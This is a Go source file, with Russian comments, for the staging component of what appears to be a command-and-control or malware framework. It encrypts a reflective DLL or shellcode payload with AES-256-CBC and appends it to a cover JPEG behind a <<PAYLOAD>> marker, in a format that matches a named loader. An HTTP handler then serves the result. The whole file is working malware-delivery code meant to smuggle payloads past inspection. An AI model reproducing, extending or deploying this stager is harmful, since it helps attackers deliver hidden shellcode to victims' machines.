// Package stage собирает стейджинг-картинку: берёт cover-картинку,
// AES-256-CBC шифрует полезную нагрузку (reflective.dll / shellcode),
// кладёт {key,iv,blob} в base64-JSON и дописывает в конец картинки
// вместе с маркером <<PAYLOAD>>.
//
// Формат совпадает с exe_stager (loader/exe_stager/execute/Steganography.cpp):
//
//	<cover bytes> <<PAYLOAD>> <base64( json{key,iv,blob} )>
//
// Ключ/IV — сырые байты в base64, blob — AES-256-CBC(PKCS7) в base64.
package stage

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"image"
	"image/color"
	"image/jpeg"
	"os"
	"path/filepath"
	"sync"
	"time"

	"server/crypto"
)

// Marker — разделитель между cover-картинкой и блобом (совпадает с лоадером).
const Marker = "<<PAYLOAD>>"

const (
	coverName   = "cover.jpg"
	payloadName = "payload.bin"
	outputName  = "test.jpg"
)

var (
	mu       sync.Mutex
	dir      = "staging"
	cached   []byte
	cacheOK  bool
	cachePay time.Time // mtime payload на момент сборки
	cacheCov time.Time // mtime cover на момент сборки
)

// Init задаёт рабочую папку стейджинга и создаёт её.
func Init(path string) error {
	if path == "" {
		path = "staging"
	}
	dir = path
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return fmt.Errorf("create staging dir: %w", err)
	}
	return nil
}

// Dir возвращает рабочую папку стейджинга.
func Dir() string { return dir }

// CoverPath — путь к cover-картинке.
func CoverPath() string { return filepath.Join(dir, coverName) }

// PayloadPath — путь к файлу полезной нагрузки (DLL/shellcode).
func PayloadPath() string { return filepath.Join(dir, payloadName) }

// OutputPath — путь к собранной картинке.
func OutputPath() string { return filepath.Join(dir, outputName) }

func statMod(path string) (time.Time, bool) {
	fi, err := os.Stat(path)
	if err != nil {
		return time.Time{}, false
	}
	return fi.ModTime(), true
}

// NeedBuild сообщает, надо ли пересобрать картинку (изменился payload/cover
// или кэша нет).
func NeedBuild() bool {
	if !cacheOK {
		return true
	}
	pm, ok := statMod(PayloadPath())
	if !ok || !pm.Equal(cachePay) {
		return true
	}
	cm, ok := statMod(CoverPath())
	if !ok || !cm.Equal(cacheCov) {
		return true
	}
	return false
}

// Build пересобирает стейджинг-картинку и сохраняет её в OutputPath.
func Build() ([]byte, error) {
	mu.Lock()
	defer mu.Unlock()
	return buildLocked()
}

// Serve возвращает собранную картинку, пересобирая её при изменении
// исходников. Используется HTTP-обработчиком.
func Serve() ([]byte, error) {
	mu.Lock()
	defer mu.Unlock()

	if !NeedBuild() {
		return cached, nil
	}
	return buildLocked()
}

func buildLocked() ([]byte, error) {
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return nil, fmt.Errorf("create staging dir: %w", err)
	}

	payloadPath := PayloadPath()
	if _, err := os.Stat(payloadPath); err != nil {
		return nil, fmt.Errorf("payload not found (%s) — задай его командой: stage payload <file>", payloadPath)
	}

	coverPath := CoverPath()
	if _, err := os.Stat(coverPath); err != nil {
		// нет cover — генерируем дефолтную картинку, чтобы эндпоинт всегда работал
		cover := generateCover()
		if err := os.WriteFile(coverPath, cover, 0o644); err != nil {
			return nil, fmt.Errorf("write default cover: %w", err)
		}
	}

	coverBytes, err := os.ReadFile(coverPath)
	if err != nil {
		return nil, fmt.Errorf("read cover: %w", err)
	}

	// AES-256-CBC над полезной нагрузкой (ключ генерируется на каждую сборку)
	enc, err := crypto.EncryptFileAES_CBC(payloadPath, 32)
	if err != nil {
		return nil, fmt.Errorf("encrypt payload: %w", err)
	}

	// JSON с теми же полями, что ждёт лоадер: key / iv / blob (в base64)
	payload := map[string]string{
		"key":  enc.Key,
		"iv":   enc.IV,
		"blob": enc.Blob,
	}
	jsonBytes, err := json.Marshal(payload)
	if err != nil {
		return nil, fmt.Errorf("marshal payload json: %w", err)
	}

	b64 := base64.StdEncoding.EncodeToString(jsonBytes)

	out := make([]byte, 0, len(coverBytes)+len(Marker)+len(b64))
	out = append(out, coverBytes...)
	out = append(out, Marker...)
	out = append(out, b64...)

	if err := os.WriteFile(OutputPath(), out, 0o644); err != nil {
		return nil, fmt.Errorf("write output image: %w", err)
	}

	cached = out
	cacheOK = true
	if m, ok := statMod(payloadPath); ok {
		cachePay = m
	}
	if m, ok := statMod(coverPath); ok {
		cacheCov = m
	}
	return out, nil
}

// generateCover рисует простой градиентный JPEG, если cover не задан.
func generateCover() []byte {
	const w, h = 320, 240
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for y := 0; y < h; y++ {
		for x := 0; x < w; x++ {
			img.Set(x, y, color.RGBA{
				R: uint8(x * 255 / w),
				G: uint8(y * 255 / h),
				B: uint8((x + y) * 255 / (w + h)),
				A: 255,
			})
		}
	}
	var buf bytes.Buffer
	_ = jpeg.Encode(&buf, img, &jpeg.Options{Quality: 85})
	return buf.Bytes()
}
